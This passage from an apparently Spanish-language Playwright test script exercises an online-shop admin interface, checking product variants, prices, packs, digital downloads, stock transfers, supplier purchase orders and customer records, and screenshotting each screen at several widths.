    await medir(pag, ancho, "hoja-variante", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Variante guardada")
    comprobar(await sale("M · Rojo · 59,90 €", "Talla: M", "Color: Rojo"), "La variante enseña sus opciones", ancho)
    await pag.click("text=Añadir variante"); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #title", "L · Rojo"); await pag.fill(".hoja #sku", f"MAI-{ancho}"); await pag.fill(".hoja #amount", "62")
    for etiqueta, valor in (("Talla", "L"), ("Color", "Rojo")):
        await pag.locator(".hoja .campo", has_text=etiqueta).locator("select").select_option(label=valor)
    await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .campo .err")
    comprobar("ya la usa otra variante" in await pag.inner_text(".hoja"), "Una referencia repetida se rechaza en su campo", ancho)
    await medir(pag, ancho, "hoja-variante-referencia-repetida", completa=False)
    await pag.fill(".hoja #sku", f"MAI-{ancho}-L"); await pag.click(".hoja button[type=submit]"); await aviso("Variante añadida")
    await pag.click("text=Añadir variante"); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #title", "Repetida")
    for etiqueta, valor in (("Talla", "M"), ("Color", "Rojo")):
        await pag.locator(".hoja .campo", has_text=etiqueta).locator("select").select_option(label=valor)
    await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .alerta")
    comprobar("misma combinación" in await pag.inner_text(".hoja"), "No se admiten dos variantes con la misma talla y color", ancho)
    await medir(pag, ancho, "hoja-variante-combinacion-repetida", completa=False)
    await pag.click(".hoja >> text=Cancelar")
    comprobar(await sale("Variantes y precios (2)", "L · Rojo · 62,00 €"), "Quedan las dos variantes buenas", ancho)

    # Precios
    larga = pag.locator(".fila", has_text="L · Rojo")
    await larga.locator("text=Precio").click(); await pag.wait_for_selector(".hoja #amount")
    # Se escribe con el teclado, despacio, mientras la hoja termina de cargar el historial: el cursor no debe saltar de campo.
    await pag.fill(".hoja #amount", "10"); await pag.click(".hoja #compareAtAmount"); await pag.wait_for_timeout(700); await pag.keyboard.type("5", delay=60)
    comprobar(await pag.input_value(".hoja #amount") == "10" and await pag.input_value(".hoja #compareAtAmount") == "5", "Al escribir en una hoja, lo escrito queda en su campo: el cursor no salta a otro", ancho)
    await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja .campo .err")
    await medir(pag, ancho, "hoja-precio-error", completa=False)
    await pag.fill(".hoja #amount", "64,5"); await pag.fill(".hoja #compareAtAmount", ""); await pag.click(".hoja button[type=submit]"); await aviso("Precio guardado")
    comprobar(await sale("L · Rojo · 64,50 €"), "El precio nuevo se ve en la variante", ancho)
    await larga.locator("text=Precio").click(); await pag.wait_for_selector(".hoja >> text=Cambios anteriores")
    en_hoja = " ".join((await pag.inner_text(".hoja")).split())
    comprobar("62,00 €" in en_hoja and "64,50 €" in en_hoja, "La hoja de precio enseña los cambios anteriores", ancho)
    await medir(pag, ancho, "hoja-precio-historial", completa=False)
    await pag.click(".hoja >> text=Cancelar")
    await larga.locator("text=Hacer principal").click(); await aviso("Variante principal cambiada")
    await medir(pag, ancho, "producto-con-variantes")
    await pag.locator(".fila", has_text="M · Rojo").locator("text=Borrar").click(); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-borrar-variante", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Variante borrada")
    comprobar(await sale("Variantes y precios (1)"), "Tras borrar queda una variante", ancho)

    # Datos, categorías, duplicar, archivar y borrar
    await pag.fill("#title", ""); await pag.fill("#slug", "Con Espacios"); await pag.click("text=Guardar el producto")
    await pag.wait_for_selector("main .campo .err")
    comprobar(await pag.locator("main .campo .err").count() == 2, "Nombre vacío y dirección con espacios: se señalan los dos", ancho)
    await medir(pag, ancho, "producto-errores")
    await pag.fill("#title", nombre_producto); await pag.fill("#slug", f"maillot-sierra-nevada-{ancho}"); await pag.fill("#vendor", "Sierra"); await pag.click("text=Guardar el producto"); await aviso("Producto guardado")
    await pag.locator("input[name=categoryIds]").nth(1).check(); await pag.click("text=Guardar las categorías"); await aviso("Categorías guardadas")
    await pag.reload(wait_until="networkidle")
    comprobar(await pag.input_value("#vendor") == "Sierra" and await pag.locator("input[name=categoryIds]:checked").count() == 2, "Lo guardado sigue ahí al volver a cargar", ancho)
    await pag.click("text=Duplicar"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-duplicar-producto", completa=False)
    await pag.click(".hoja button[type=submit]")
    await pag.wait_for_function("document.querySelector('h1')?.innerText.startsWith('Copia de')")
    comprobar(pag.url.rsplit("/", 1)[1] != producto and await sale("Borrador", "L · Rojo · 64,50 €", "Sin referencia"), "La copia nace en borrador, con el precio y sin la referencia", ancho)
    comprobar(await sale("Fotos (2)"), "La copia lleva las mismas fotos", ancho)
    await pag.click("text=Archivar"); await pag.wait_for_selector(".hoja"); await pag.click(".hoja .btn.principal"); await aviso("Producto archivado")
    comprobar(await sale("Está archivado"), "Archivado lo dice y ofrece recuperarlo", ancho)
    await medir(pag, ancho, "producto-archivado")
    await pag.click("text=Borrar el producto"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-borrar-producto", completa=False)
    await pag.click(".hoja .btn.principal"); await pag.wait_for_url(re.compile(r"/productos\?tienda="))
    await pag.wait_for_selector("#lista-productos")
    en_lista = " ".join((await pag.inner_text("#lista-productos")).split())
    comprobar(nombre_producto in en_lista and "Copia de" not in en_lista and "64,50 €" in en_lista, "La lista enseña el producto con su precio, y no la copia borrada", ancho)
    await pag.wait_for_function("[...document.querySelectorAll('#lista-productos img.miniatura')].some(i => i.complete && i.naturalWidth > 0)")
    comprobar(await pag.locator("#lista-productos img.miniatura").count() >= 1, "En la lista, el producto lleva su foto de portada", ancho)
    await medir(pag, ancho, "productos")
    await exportar(pag, ancho, "productos", "Identificador;Nombre;Descripción", 1)
    await pag.fill("#busca-productos", f"mai-{ancho}-l"); await pag.press("#busca-productos", "Enter"); await pag.wait_for_url("**q=mai-**")
    comprobar(nombre_producto in await pag.inner_text("#lista-productos"), "Se encuentra por la referencia", ancho)
    await pag.fill("#busca-productos", "esto no existe"); await pag.click("form[role=search] button"); await pag.wait_for_selector("text=Ningún producto coincide")
    await medir(pag, ancho, "productos-sin-coincidencias")
    await pag.click(".pestanas >> text=Archivados"); await pag.wait_for_url("**estado=archivados**")
    await medir(pag, ancho, "productos-archivados")

    # Un pack: junta el maillot y dos bidones a un precio propio, sin existencias propias
    T = f"/stores/{tienda_de_productos}"
    bidon = await api(pag, "POST", T + "/products", {"title": f"Bidón térmico {ancho}", "variant": {"sku": f"BID-{ancho}", "weightGrams": 120, "price": {"amount": "12"}}})
    pack = await api(pag, "POST", T + "/products", {"title": f"Pack de ruta {ancho}", "variant": {"price": {"amount": "79"}}})
    comprobar(bidon["status"] == 201 and pack["status"] == 201, "Se preparan un bidón y un producto para el pack", ancho)
    await pag.goto(f"{BASE}/productos/{tienda_de_productos}/{pack['datos']['id']}", wait_until="networkidle")
    comprobar(await sale("Pack", "Un pack junta productos que ya vendes", "Convertir en pack"), "Un producto de una sola variante ofrece convertirse en pack", ancho)
    await pag.click("text=Convertir en pack"); await pag.wait_for_selector(".hoja #parte")
    async def elegir_parte(texto):
        await pag.select_option(".hoja #parte", await pag.locator(".hoja #parte option", has_text=texto).first.get_attribute("value"))
    await elegir_parte(nombre_producto)
    await pag.click(".hoja >> text=Añadir al pack")
    await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .alerta")
    comprobar("al menos dos cosas" in await pag.inner_text(".hoja"), "Con una sola cosa, el pack no se guarda y dice por qué", ancho)
    await medir(pag, ancho, "hoja-pack-error", completa=False)
    await elegir_parte(f"Bidón térmico {ancho}")
    await pag.fill(".hoja #cuantas", "0"); await pag.click(".hoja >> text=Añadir al pack"); await pag.wait_for_selector(".hoja .campo .err")
    comprobar("de 1 a 99" in await pag.inner_text(".hoja"), "Cuántas lleva tiene que ser de 1 a 99", ancho)
    await pag.fill(".hoja #cuantas", "2"); await pag.click(".hoja >> text=Añadir al pack")
    comprobar(await sale_en_hoja(f"1 × {nombre_producto}", f"2 × Bidón térmico {ancho}", f"Ref. BID-{ancho}"), "En la hoja se ve lo que lleva y cuántas de cada cosa", ancho)
    await medir(pag, ancho, "hoja-pack", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Ya es un pack")
    comprobar(await sale("Lo que lleva el pack (2)", f"2 × Bidón térmico {ancho}", "Se vende mientras quede de todo lo que lleva", "Dejar de ser pack")
      and await pag.locator("main button", has_text="Añadir variante").count() == 0, "El pack enseña lo que lleva, y no deja añadirle variantes", ancho)
    await medir(pag, ancho, "producto-pack")
    await pag.click("text=Dejar de ser pack"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-quitar-pack", completa=False)
    await pag.click(".hoja >> text=Cancelar")
    await pag.goto(f"{BASE}/productos?tienda={tienda_de_productos}", wait_until="networkidle")
    comprobar(f"Pack de ruta {ancho}" in await pag.inner_text("#lista-productos") and "pack" in (await pag.inner_text("#lista-productos")).lower(), "En la lista, el pack se distingue", ancho)

    # Un producto digital: sin peso, y se entrega por descarga
    await pag.goto(f"{BASE}/productos/nuevo?tienda={digital}", wait_until="networkidle")
    comprobar(await pag.locator("#weightGrams").count() == 0 and await pag.locator("#delivery").count() == 0, "En una tienda digital no se pregunta el peso ni cómo llega", ancho)
    await medir(pag, ancho, "crear-producto-digital")
    await pag.fill("#title", f"Control de gastos 2027 · edición {ancho}"); await pag.fill("#amount", "9,99"); await pag.click("main form button[type=submit]")
    await pag.wait_for_url(re.compile(r"/productos/[0-9a-f-]{36}/[0-9a-f-]{36}$")); await pag.wait_for_selector("#slug")
    comprobar(await sale("Se entrega por descarga", "Única · 9,99 €"), "El producto digital dice que se entrega por descarga", ancho)
    await medir(pag, ancho, "producto-digital")
    # El archivo que se descarga al comprarlo
    comprobar(await sale("Falta el archivo que se descarga"), "Sin archivo, el producto digital avisa de que falta", ancho)
    producto_digital = pag.url.rsplit("/", 1)[1]
    await pag.locator(".fila", has_text="Única").locator("button", has_text="Archivo").click(); await pag.wait_for_selector(".hoja")
    await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .err")
    comprobar("Sube el archivo que se descarga" in await pag.inner_text(".hoja"), "Guardar sin archivo dice que falta subirlo", ancho)
    await medir(pag, ancho, "hoja-archivo-descarga-vacia", completa=False)
    await pag.locator(".hoja input[type=file]").set_input_files(str(ARCHIVOS / "control-de-gastos-2027.pdf"))
    await pag.wait_for_selector(".hoja >> text=nuevo, falta guardar")
    comprobar(await pag.locator(".hoja .err").count() == 0, "Al subir el archivo, desaparece el aviso de que faltaba", ancho)
    await pag.fill(".hoja #name", "Control de gastos 2027"); await pag.fill(".hoja #downloadLimit", "3")
    await medir(pag, ancho, "hoja-archivo-descarga", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Archivo guardado")
    comprobar(await sale("Se descarga", "Archivo: Control de gastos 2027.pdf", "3 descargas · 30 días"), "El producto digital dice qué archivo se lleva quien lo compre", ancho)
    await medir(pag, ancho, "producto-digital-con-archivo")
    await pag.goto(BASE + "/productos", wait_until="networkidle")
    comprobar(await pag.locator("#tienda").count() == 1, "Con varias tiendas, el catálogo deja elegir de cuál", ancho)
    await medir(pag, ancho, "productos-con-selector")
    await pag.goto(f"{BASE}/productos/{tienda}/00000000-0000-4000-8000-000000000000", wait_until="networkidle")
    comprobar("Página no encontrada" in await pag.inner_text("body"), "Un producto que no existe da «no encontrado»", ancho)

    # ───── Existencias: ajustar, crear otro almacén, traspasar y avisar de que quedan pocas ─────
    await pag.goto(f"{BASE}/productos/existencias?tienda={tienda}", wait_until="networkidle")
    comprobar(await sale(nombre_producto + " · L · Rojo · 0 unidades", "Agotado", "Almacén principal"), "Lo que se envía aparece en existencias, a cero y como agotado", ancho)
    await medir(pag, ancho, "existencias")
    linea = pag.locator("#lista-existencias .fila", has_text=nombre_producto).first
    await linea.locator("text=Ajustar").click(); await pag.wait_for_selector(".hoja"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja .campo .err")
    await medir(pag, ancho, "hoja-ajustar-error", completa=False)
    await pag.click(".hoja #unidades"); await pag.keyboard.type("12", delay=60); await pag.click(".hoja #note"); await pag.keyboard.type("Recuento inicial", delay=20)
    comprobar(await pag.input_value(".hoja #unidades") == "12" and await pag.input_value(".hoja #note") == "Recuento inicial", "Tras un error, al corregir escribiendo, cada cosa queda en su campo", ancho)
    await pag.click(".hoja button[type=submit]"); await aviso("Existencias ajustadas")
    comprobar(await sale("L · Rojo · 12 unidades", "+12", "Ajuste a mano", "«Recuento inicial»"), "El recuento queda en la lista y en las entradas y salidas", ancho)
    nave = f"Nave del polígono {ancho}"
    await pag.click("text=Crear almacén"); await pag.wait_for_selector(".hoja"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja .campo .err")
    await medir(pag, ancho, "hoja-crear-almacen-error", completa=False)
    await pag.fill(".hoja #name", nave); await pag.fill(".hoja #city", "Valdepeñas"); await pag.click(".hoja button[type=submit]"); await aviso("Almacén creado")
    await pag.locator("label.casilla", has_text=nave).locator("input").check(); await pag.click("text=Guardar los almacenes de la tienda"); await aviso("Almacenes de la tienda guardados")
    await pag.wait_for_selector("#lista-existencias >> text=Traspasar")
    await linea.locator("text=Traspasar").click(); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #unidades", "50"); await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .campo .err")
    comprobar("No hay bastante: en ese almacén hay 12" in await pag.inner_text(".hoja"), "No se puede traspasar más de lo que hay, y se dice cuánto hay", ancho)
    await medir(pag, ancho, "hoja-traspasar-error", completa=False)
    await pag.fill(".hoja #unidades", "5"); await pag.click(".hoja button[type=submit]"); await aviso("Traspaso hecho")
    comprobar(await sale("L · Rojo · 12 unidades", "7 en Almacén principal", f"5 en {nave}", "Traspaso: entrada", "Traspaso: salida"), "El traspaso reparte las unidades entre los dos almacenes sin cambiar el total", ancho)
    await linea.locator("text=Aviso").click(); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #umbral", "15"); await medir(pag, ancho, "hoja-aviso", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Aviso guardado")
    comprobar(await sale("aviso con 15", "Quedan pocas"), "Con 12 unidades y aviso en 15, dice que quedan pocas", ancho)
    await medir(pag, ancho, "existencias-con-movimientos")
    await linea.locator("text=Ajustar").click(); await pag.wait_for_selector(".hoja")
    await pag.select_option(".hoja #modo", "restar"); await pag.fill(".hoja #unidades", "20"); await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .alerta")
    comprobar("No hay bastante" in await pag.inner_text(".hoja"), "No se pueden restar más unidades de las que hay", ancho)
    await medir(pag, ancho, "hoja-ajustar-de-mas", completa=False)
    await pag.click(".hoja >> text=Cancelar")
    await pag.locator(".fila", has_text=nave).locator("text=Borrar").click(); await pag.wait_for_selector(".hoja"); await pag.click(".hoja .btn.principal")
    await pag.wait_for_selector(".hoja .alerta")
    comprobar("Quedan 5 unidades" in await pag.inner_text(".hoja"), "Un almacén con género no se puede borrar, y se dice cuánto queda", ancho)
    await medir(pag, ancho, "hoja-borrar-almacen-con-genero", completa=False)
    await pag.click(".hoja >> text=Cancelar")
    await pag.click(".pestanas >> text=Quedan pocas"); await pag.wait_for_url("**ver=pocas**")
    comprobar(await sale("L · Rojo · 12 unidades"), "La pestaña de pocas existencias enseña la variante con aviso", ancho)
    await medir(pag, ancho, "existencias-pocas")
    await pag.goto(f"{BASE}/productos/existencias?tienda={digital}", wait_until="networkidle")
    comprobar("no lleva existencias" in await pag.inner_text("main"), "Una tienda digital no lleva existencias y lo dice", ancho)
    await medir(pag, ancho, "existencias-digital")

    # ───── Compras: dar de alta un proveedor, pedirle género, recibirlo por partes, cancelar y borrar ─────
    compras = f"{BASE}/productos/compras?tienda={tienda}"
    proveedor = f"Textiles Manchegos {ancho}, Sociedad Limitada"
    await pag.goto(compras, wait_until="networkidle")
    texto = await pag.inner_text("main")
    comprobar("No hay nada por llegar" in texto and "Nuevo pedido de compra" not in texto and "Da de alta abajo" in texto if ancho == ANCHOS[0][0] else "Pedidos de compra" in texto, "Sin proveedores no se ofrece pedir, y se dice qué falta", ancho)
    await medir(pag, ancho, "compras-al-empezar")
    await pag.click("text=Añadir proveedor"); await pag.wait_for_selector(".hoja"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja .campo .err")
    await medir(pag, ancho, "hoja-proveedor-error", completa=False)
    await pag.click(".hoja #name"); await pag.keyboard.type(proveedor, delay=15); await pag.click(".hoja #leadTimeDays"); await pag.keyboard.type("10", delay=40)
    comprobar(await pag.input_value(".hoja #name") == proveedor and await pag.input_value(".hoja #leadTimeDays") == "10", "En la hoja del proveedor, al corregir escribiendo, cada cosa queda en su campo", ancho)
    comprobar(await pag.locator(".hoja .campo .err").count() == 0, "El error de un campo se quita en cuanto se corrige, sin esperar a guardar", ancho)
    await pag.fill(".hoja #email", "pedidos@textilesmanchegos.es"); await pag.fill(".hoja #phone", "926 111 222"); await pag.select_option(".hoja #country", "ES")
    await pag.fill(".hoja #notes", "Pedido mínimo: 20 unidades. Preguntar por Maribel.")
    await medir(pag, ancho, "hoja-proveedor", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Proveedor dado de alta")
    comprobar(await sale(proveedor, "pedidos@textilesmanchegos.es · 926 111 222 · España · tarda 10 días", "Nuevo pedido de compra"), "El proveedor queda en la lista con sus datos y ya se puede pedir", ancho)

    async def elegir_variante():
        valor = await pag.eval_on_selector("#variantId", "s => [...s.options].find(o => o.text.includes('L · Rojo')).value")
        await pag.select_option("#variantId", valor)

    async def nueva_compra(cuantas, coste):
        """Crea un pedido de compra en borrador con una línea y deja abierta su ficha."""
        await pag.goto(f"{BASE}/productos/compras/nuevo?tienda={tienda}", wait_until="networkidle")
        await pag.select_option("#supplierId", label=proveedor); await pag.select_option("#warehouseId", label="Almacén principal")
        await elegir_variante()
        await pag.fill("#unidades", cuantas); await pag.fill("#coste", coste); await pag.click("text=Añadir a la lista"); await pag.wait_for_selector("#total-compra")
        await pag.click("main form button[type=submit]"); await aviso("Pedido de compra creado en borrador")
        await pag.wait_for_url(re.compile(r"/productos/compras/[0-9a-f-]{36}\?")); await pag.wait_for_load_state("networkidle")

    await pag.click("text=Nuevo pedido de compra"); await pag.wait_for_url("**/productos/compras/nuevo**"); await pag.wait_for_load_state("networkidle")
    await medir(pag, ancho, "compra-nueva")
    await pag.click("main form button[type=submit]")
    comprobar(await sale("Añade a la lista al menos un producto", "Elige a qué almacén llega"), "Un pedido sin almacén ni productos no se guarda, y se dice qué falta", ancho)
    await medir(pag, ancho, "compra-nueva-error")
    await pag.select_option("#supplierId", label=proveedor); await pag.select_option("#warehouseId", label="Almacén principal"); await pag.fill("#expectedAt", "2026-12-15")
    await pag.click("#busca-variante"); await pag.keyboard.type("nada-de-esto", delay=15); await pag.keyboard.press("Enter")
    comprobar(await sale("Nada coincide", "No hay nada con «nada-de-esto»"), "Buscar algo que no existe lo dice, sin enviar el formulario", ancho)
    await medir(pag, ancho, "compra-nueva-sin-resultados")
    await pag.fill("#busca-variante", f"MAI-{ancho}"); await pag.click("main .barra-f button"); await pag.wait_for_selector("#variantId")
    comprobar(await pag.locator("#variantId option").count() == 1, "Buscar por referencia deja solo esa variante para elegir", ancho)
    await pag.click("text=Añadir a la lista"); await pag.wait_for_selector("main .campo .err")
    await medir(pag, ancho, "compra-nueva-linea-error")
    await pag.click("#unidades"); await pag.keyboard.type("30", delay=60)
    await pag.click("main form button[type=submit]")
    comprobar(await sale("Has empezado una línea"), "Con una línea a medio escribir no se guarda: se avisa en vez de perderla", ancho)
    await medir(pag, ancho, "compra-nueva-linea-a-medias")
    await pag.click("#coste"); await pag.keyboard.type("24,5", delay=60)
    comprobar(await pag.input_value("#unidades") == "30" and await pag.input_value("#coste") == "24,5", "En la línea, al corregir escribiendo, cada cosa queda en su campo", ancho)
    await pag.keyboard.press("Enter")
    comprobar(await sale("Qué pides (1)", "L · Rojo · 735,00 €", "30 × 24,50 €", "Total del pedido", "Ya está todo en la lista") and "Has empezado" not in await pag.inner_text("main"), "Intro añade la línea a la lista con su importe, sin enviar el formulario", ancho)
    await medir(pag, ancho, "compra-nueva-con-lineas")
    await pag.click("main form button[type=submit]"); await aviso("Pedido de compra creado en borrador")
    await pag.wait_for_url(re.compile(r"/productos/compras/[0-9a-f-]{36}\?")); await pag.wait_for_load_state("networkidle")
    ficha_compra = pag.url
    numero = re.search(r"OC-\d{6}", await pag.inner_text("h1")).group(0)
    comprobar(await sale("Es un borrador", "L · Rojo · 735,00 €", "0 de 30", "15 dic 2026", "Almacén principal", proveedor), "El borrador abre su ficha con el proveedor, el almacén, la fecha y la línea", ancho)
    await medir(pag, ancho, "compra-borrador")
    await pag.click("main >> text=Cambiar"); await pag.wait_for_url("**/cambiar**"); await pag.wait_for_load_state("networkidle")
    comprobar(await sale("Qué pides (1)", "30 × 24,50 €") and await pag.input_value("#expectedAt") == "2026-12-15", "Al cambiar el borrador, el formulario llega con lo que tenía", ancho)
    await pag.click("main >> text=Quitar"); await pag.wait_for_selector("#variantId"); await elegir_variante()
    await pag.fill("#unidades", "40"); await pag.fill("#coste", "24,50"); await pag.click("text=Añadir a la lista"); await pag.wait_for_selector("#total-compra")
    await medir(pag, ancho, "compra-cambiar")
    await pag.click("main form button[type=submit]"); await aviso("Pedido de compra guardado"); await pag.wait_for_url(ficha_compra); await pag.wait_for_load_state("networkidle")
    comprobar(await sale("L · Rojo · 980,00 €", "0 de 40"), "El borrador cambiado enseña las unidades y el total nuevos", ancho)
    await pag.click("text=Dar por enviado"); await aviso("Pedido dado por enviado")
    comprobar(await sale("Enviado al proveedor el", "Apuntar lo recibido", "Faltan 40") and "Es un borrador" not in await pag.inner_text("main"), "Dado por enviado, deja de ser un borrador y ya admite recibir", ancho)
    await medir(pag, ancho, "compra-enviada")

    await pag.goto(compras, wait_until="networkidle")
    comprobar(await sale(f"{numero} · {proveedor}", "1 línea · 980,00 € · llega a Almacén principal · previsto para el 15 dic 2026", "Enviado al proveedor"), "El pedido enviado sale en la lista de los que están por llegar", ancho)
    await medir(pag, ancho, "compras-con-pedido")
    await pag.locator(".fila", has_text=proveedor).locator("text=Borrar").click(); await pag.wait_for_selector(".hoja"); await pag.click(".hoja .btn.principal")
    await pag.wait_for_selector(".hoja .alerta")
    comprobar("tiene pedidos de compra sin terminar" in await pag.inner_text(".hoja"), "Un proveedor con un pedido a medias no se borra, y se dice por qué", ancho)
    await medir(pag, ancho, "hoja-borrar-proveedor-con-pedido", completa=False)
    await pag.click(".hoja >> text=Cancelar")
    await pag.locator(".fila", has_text=numero).locator("text=Abrir").click(); await pag.wait_for_url(ficha_compra); await pag.wait_for_load_state("networkidle")

    await pag.click("text=Apuntar lo recibido"); await pag.wait_for_selector(".hoja")
    campo = ".hoja input[id^='llega-']"
    comprobar(await pag.input_value(campo) == "40", "La hoja de recibir propone lo que falta por llegar", ancho)
    await pag.fill(campo, "50"); await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .alerta")
    comprobar("solo faltan por llegar 40" in await pag.inner_text(".hoja"), "No se puede recibir más de lo pedido, y se dice cuánto falta", ancho)
    await medir(pag, ancho, "hoja-recibir-error", completa=False)
    await pag.fill(campo, ""); await pag.click(campo); await pag.keyboard.type("25", delay=60)
    comprobar(await pag.input_value(campo) == "25", "Tras el error, lo que se escribe se queda en su campo", ancho)
    await pag.click(".hoja button[type=submit]"); await aviso("Género recibido")
    comprobar(await sale("Recibido en parte", "25 recibidas", "Faltan 15", "25 de 40"), "Lo recibido queda apuntado en la línea y el pedido pasa a «recibido en parte»", ancho)
    await medir(pag, ancho, "compra-recibida-en-parte")
    await pag.goto(f"{BASE}/productos/existencias?tienda={tienda}", wait_until="networkidle")
    comprobar(await sale("L · Rojo · 37 unidades", "32 en Almacén principal", "+25", "Compra a proveedor", f"«{numero}»"), "Las 25 recibidas han entrado en el almacén del pedido y quedan como compra en los movimientos", ancho)
    await medir(pag, ancho, "existencias-tras-la-compra")
    await pag.goto(ficha_compra, wait_until="networkidle")
    await pag.click("text=Apuntar lo recibido"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-recibir", completa=False)
    await pag.click(".hoja button[type=submit]"); await aviso("Género recibido")
    comprobar(await sale("Recibido entero el", "Ha llegado todo", "40 de 40") and await pag.locator("main button").count() == 0, "Recibido todo, el pedido queda cerrado y sin botones", ancho)
    await medir(pag, ancho, "compra-recibida")

    await nueva_compra("10", "1")
    await pag.click("text=Borrar el borrador"); await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-borrar-borrador", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Borrador borrado"); await pag.wait_for_url("**/productos/compras?tienda=**"); await pag.wait_for_load_state("networkidle")
    comprobar(await sale("No hay nada por llegar"), "Borrado el borrador, no queda nada por llegar", ancho)
    await medir(pag, ancho, "compras-sin-pendientes")
    await nueva_compra("10", "1")
    await pag.click("text=Dar por enviado"); await aviso("Pedido dado por enviado"); await pag.wait_for_selector("text=Apuntar lo recibido")
    await pag.click("text=Apuntar lo recibido"); await pag.wait_for_selector(".hoja"); await pag.fill(campo, "4"); await pag.click(".hoja button[type=submit]"); await aviso("Género recibido")
    await pag.wait_for_selector("text=Faltan 6")
    await pag.click("text=Cancelar el pedido"); await pag.wait_for_selector(".hoja")
    comprobar("Las 4 unidades que ya llegaron se quedan en el almacén" in await pag.inner_text(".hoja"), "Antes de cancelar se dice qué pasa con lo que ya llegó", ancho)
    await medir(pag, ancho, "hoja-cancelar-compra", completa=False)
    await pag.click(".hoja .btn.principal"); await aviso("Pedido cancelado")
    comprobar(await sale("Se canceló con 4 unidades ya recibidas", "Quedaron 6 sin llegar") and await pag.locator("main button").count() == 0, "Cancelado, conserva lo recibido y ya no admite nada más", ancho)
    await medir(pag, ancho, "compra-cancelada")
    await pag.goto(compras + "&ver=todos", wait_until="networkidle")
    comprobar(await sale(numero, "Recibido", "Cancelado", "recibido el"), "La pestaña «Todos» conserva los pedidos recibidos y cancelados", ancho)
    await medir(pag, ancho, "compras-todos")
    await pag.locator(".fila", has_text=proveedor).locator("text=Borrar").click(); await pag.wait_for_selector(".hoja"); await pag.click(".hoja .btn.principal"); await aviso("Proveedor borrado")
    await pag.wait_for_function(f"![...document.querySelectorAll('.lista.plana .fila')].some(f => f.innerText.includes('{proveedor}'))")
    comprobar(await sale(f"{numero} · {proveedor}"), "Borrado el proveedor, sus pedidos antiguos lo conservan", ancho)
    await pag.goto(f"{BASE}/productos/compras?tienda={digital}", wait_until="networkidle")
    comprobar("no compra género" in await pag.inner_text("main"), "Una tienda digital no compra género y lo dice", ancho)
    await medir(pag, ancho, "compras-digital")
    await pag.goto(f"{BASE}/productos/compras/00000000-0000-4000-8000-000000000000", wait_until="networkidle")
    comprobar("Página no encontrada" in await pag.inner_text("body"), "Un pedido de compra que no existe da «no encontrado»", ancho)

    # ───── Los clientes: alta, datos, permisos, direcciones, grupos, descargar sus datos y borrarlos ─────
    await pag.goto(f"{BASE}/clientes?tienda={tienda}", wait_until="networkidle")
    comprobar("Aún no hay clientes" in await pag.inner_text("main"), "Una tienda nueva no tiene clientes y lo dice", ancho)
    await medir(pag, ancho, "clientes-vacio")
    await pag.click("text=Añadir cliente"); await pag.wait_for_selector(".hoja"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja .campo .err")
    await medir(pag, ancho, "hoja-cliente-error", completa=False)
    correo_cliente = f"lucia.ortega.{ancho}@ejemplo.es"
    await pag.fill(".hoja #email", correo_cliente); await pag.fill(".hoja #firstName", "Lucía"); await pag.fill(".hoja #lastName", "Ortega Ruiz de la Hermosa y Villanueva"); await pag.fill(".hoja #phone", "600 111 222")
    await pag.check(".hoja input[name=marketingEmail]"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_url(re.compile(r"/clientes/[0-9a-f-]{36}/[0-9a-f-]{36}$")); await pag.wait_for_selector("#email")
    ficha_cliente = pag.url
    comprobar(await sale("Lucía Ortega Ruiz de la Hermosa y Villanueva", "Lo ha dado", "Dio el permiso: correos con novedades y ofertas", "Sin direcciones"), "El cliente se abre con el permiso de correos que se marcó al darlo de alta", ancho)
    await medir(pag, ancho, "cliente")
    await pag.fill("#email", "no-es-un-correo"); await pag.click("text=Guardar el cliente"); await pag.wait_for_selector("main .campo .err")
    await medir(pag, ancho, "cliente-error")
    await pag.fill("#email", correo_cliente); await pag.fill("#notes", "Prefiere que la llamen por la tarde."); await pag.click("text=Guardar el cliente"); await aviso("Cliente guardado")
    await pag.locator(".fila", has_text="Mensajes al móvil").locator("[role=switch]").click(); await aviso("Permiso apuntado")
    await pag.locator(".fila", has_text="Correos con novedades").locator("[role=switch]").click(); await aviso("Permiso retirado")
    comprobar(await sale("Retiró el permiso: correos con novedades y ofertas", "Dio el permiso: mensajes al móvil con ofertas"), "Cada permiso dado o retirado queda en el historial", ancho)
    await pag.click("text=Añadir dirección"); await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #line1", "Calle Real, 12, 2.º B"); await pag.fill(".hoja #postalCode", "1324"); await pag.fill(".hoja #city", "La Solana"); await pag.fill(".hoja #region", "Ciudad Real")
    await pag.click(".hoja button[type=submit]"); await pag.wait_for_selector(".hoja .campo .err")
    comprobar("cinco cifras" in await pag.inner_text(".hoja"), "Un código postal español de cuatro cifras se rechaza en su campo", ancho)
    await medir(pag, ancho, "hoja-direccion-error", completa=False)
